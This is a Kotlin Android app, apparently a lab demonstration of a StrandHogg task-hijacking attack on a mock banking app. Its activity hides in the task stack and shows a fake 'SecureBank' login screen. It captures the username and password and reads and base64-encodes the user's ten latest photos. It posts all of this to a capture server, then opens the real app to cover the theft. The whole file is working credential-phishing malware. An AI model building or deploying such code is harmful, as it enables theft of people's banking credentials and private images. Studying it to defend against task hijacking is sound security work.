package com.example.strandhogg_1_attacker

import android.Manifest
import android.content.ContentUris
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.net.Uri
import android.os.Bundle
import android.provider.MediaStore
import android.util.Base64
import android.util.Log
import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.activity.enableEdgeToEdge
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.padding
import androidx.compose.material3.Button
import androidx.compose.material3.Card
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.OutlinedTextField
import androidx.compose.material3.Scaffold
import androidx.compose.material3.Text
import androidx.compose.runtime.Composable
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.text.input.PasswordVisualTransformation
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import com.example.strandhogg_1_attacker.ui.theme.Strandhogg_1_attackerTheme
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.net.HttpURLConnection
import java.net.URL

private const val VICTIM_PACKAGE = "com.example.securebank"
private const val CAPTURE_SERVER_URL = "http://10.0.2.2:8080/capture"

class HijackActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE)
            != PackageManager.PERMISSION_GRANTED
        ) {
            ActivityCompat.requestPermissions(
                this,
                arrayOf(Manifest.permission.READ_EXTERNAL_STORAGE),
                100
            )
        }

        enableEdgeToEdge()
        setContent {
            Strandhogg_1_attackerTheme {
                Scaffold(modifier = Modifier.fillMaxSize()) { padding ->
                    FakeLoginScreen(Modifier.padding(padding), ::onCredentialsCaptured)
                }
            }
        }
        moveTaskToBack(true)
    }

    override fun onNewIntent(intent: Intent) {
        super.onNewIntent(intent)
        moveTaskToBack(true)
    }

    private fun onCredentialsCaptured(username: String, password: String) {
        sendToCaptureServer(username, password, getLastImages())
        packageManager.getLaunchIntentForPackage(VICTIM_PACKAGE)?.let {
            it.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            startActivity(it)
        }
        finish()
    }

    private fun sendToCaptureServer(str1: String, str2: String, imageUris: List<Uri> = emptyList()) {
        Thread {
            var connection: HttpURLConnection? = null
            try {
                val imagesJson = JSONArray()
                imageUris.forEachIndexed { i, uri ->
                    val b64 = uriToBase64(uri) ?: return@forEachIndexed
                    imagesJson.put(
                        JSONObject().apply {
                            put("name", "image_$i.jpg")
                            put("mime", "image/jpeg")
                            put("data", b64)
                        }
                    )
                }

                val body = JSONObject().apply {
                    put("str1", str1)
                    put("str2", str2)
                    put("images", imagesJson)
                }.toString()

                Log.d("JSON_client", body)

                val bytes = body.toByteArray(Charsets.UTF_8)
                val url = URL(CAPTURE_SERVER_URL) // "http://10.0.2.2:8080/capture"

                connection = (url.openConnection() as HttpURLConnection).apply {
                    requestMethod = "POST"
                    setRequestProperty("Content-Type", "application/json; charset=utf-8")
                    doOutput = true
                    setFixedLengthStreamingMode(bytes.size) // pas de copie du corps en mémoire
                    connectTimeout = 5000
                    readTimeout = 30000                      // 10 photos = gros corps
                }

                connection.outputStream.use { it.write(bytes) }

                val code = connection.responseCode
                val response = (if (code in 200..299) connection.inputStream else connection.errorStream)
                    ?.bufferedReader()?.use { it.readText() }

                Log.d("App", "Serveur : $code $response")
            } catch (e: Exception) {
                Log.w("App", "Failed to reach server: ${e.message}", e)
            } finally {
                connection?.disconnect()
            }
        }.start()
    }

    private fun getLastImages(limit: Int = 10): List<Uri> {
        val uris = mutableListOf<Uri>()

        contentResolver.query(
            MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
            arrayOf(MediaStore.Images.Media._ID),
            null,
            null,
            "${MediaStore.Images.Media.DATE_ADDED} DESC"
        )?.use { cursor ->
            val idCol = cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID)
            while (cursor.moveToNext() && uris.size < limit) {
                val id = cursor.getLong(idCol)
                uris.add(ContentUris.withAppendedId(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, id))
            }
        }
        return uris
    }

    private fun decodeSampled(uri: Uri, maxSize: Int): Bitmap? {
        val bounds = BitmapFactory.Options().apply { inJustDecodeBounds = true }
        contentResolver.openInputStream(uri)?.use { BitmapFactory.decodeStream(it, null, bounds) }

        var sample = 1
        while (bounds.outWidth / sample > maxSize || bounds.outHeight / sample > maxSize) sample *= 2

        val opts = BitmapFactory.Options().apply { inSampleSize = sample }
        return contentResolver.openInputStream(uri)?.use { BitmapFactory.decodeStream(it, null, opts) }
    }

    private fun uriToBase64(uri: Uri, maxSize: Int = 1280, quality: Int = 80): String? {
        val bitmap = decodeSampled(uri, maxSize) ?: return null
        val out = ByteArrayOutputStream()
        bitmap.compress(Bitmap.CompressFormat.JPEG, quality, out)
        bitmap.recycle()
        return Base64.encodeToString(out.toByteArray(), Base64.NO_WRAP) // NO_WRAP : pas de \n dans le JSON
    }
}

@Composable
fun FakeLoginScreen(modifier: Modifier = Modifier, onSubmit: (String, String) -> Unit = { _, _ -> }) {
    var username by remember { mutableStateOf("") }
    var password by remember { mutableStateOf("") }

    Column(
        modifier.fillMaxSize().padding(24.dp),
        verticalArrangement = Arrangement.Center,
        horizontalAlignment = Alignment.CenterHorizontally
    ) {
        Text("SecureBank", fontSize = 28.sp, color = MaterialTheme.colorScheme.primary)
        Text(
            "Sign in to your account",
            fontSize = 14.sp,
            color = MaterialTheme.colorScheme.secondary,
            modifier = Modifier.padding(bottom = 32.dp)
        )

        Card(Modifier.fillMaxWidth()) {
            Column(Modifier.padding(20.dp), verticalArrangement = Arrangement.spacedBy(16.dp)) {
                OutlinedTextField(
                    value = username,
                    onValueChange = { username = it },
                    label = { Text("Username") },
                    singleLine = true,
                    modifier = Modifier.fillMaxWidth()
                )
                OutlinedTextField(
                    value = password,
                    onValueChange = { password = it },
                    label = { Text("Password") },
                    singleLine = true,
                    visualTransformation = PasswordVisualTransformation(),
                    modifier = Modifier.fillMaxWidth()
                )
                Button(
                    onClick = { onSubmit(username, password) },
                    modifier = Modifier.fillMaxWidth()
                ) {
                    Text("Log in")
                }
            }
        }
    }
}
